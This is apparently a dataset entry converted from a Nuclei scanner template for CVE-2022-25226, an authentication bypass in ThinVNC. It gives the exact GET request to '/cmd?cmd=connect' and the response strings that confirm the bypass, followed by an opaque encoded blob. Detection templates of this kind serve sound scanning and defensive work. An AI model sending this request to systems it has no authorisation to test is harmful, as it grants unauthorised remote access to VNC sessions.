# Slot: 29d1bfc5dc74bea8
## Domain
security/nuclei/critical

## Invariant
ThinVNC - Authentication Bypass

## Context
tags: cve, cve2022, thinvnc, auth-bypass, vuln
cwe: 
provenance: nuclei-templates/http/cves/2022/CVE-2022-25226.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/cmd?cmd=connect']

## Gate
- word part=body values=['cmd":"connectStatus', 'authStatus":1'] cond=and
- status part=body values=[200] cond=or

## Embedding
7fT7/g0B/xb5/xD2GAAcA/YG+AkIDgIA8AkI8+/L/wX2BQ7v//D9Aw716PIB/xEAEBANCgkd/eUPCBX+DQzNFQUFAt7w/vkG3hMIGvkFFOv58fYKAADvGyLt8PMfBeXyF+jwf/4C7uwU+vLtBv0kAx7mC/cJE+sZ8PEP9wX+CBwREgcAA/wFAvoIAfIGHAXx+QnvEPvZCh/mAPgLBAvnCRbp9DMD3AcXA/js6PzqBhD+BecV5vDyD/n/8vkLAtXu6/gE+vPv7uAlERET7/sB+Q377Qj9COXx+BoX8/EH8I349Q//8Pnp8/UbIeTk9xgR9AUR/fj7CBAGNAMVAPQFA98ZB/MOEfryCvrgD/v7DRUADBEFHhT17/H+DADt6+z+CBQIIPL+GAHs/hHv8/jvCvb6/fYW+woRA+sGCwEYDKQEBw4K/xfg0PIP/QQUAgwR/PPx9gQ0AewD/w8CDfQAGAIMBgX5FPf1De4GBusDCBv7BO8B+BgmBvP9A/0KFRHz

## Metadata
- source: marked
- severity: critical
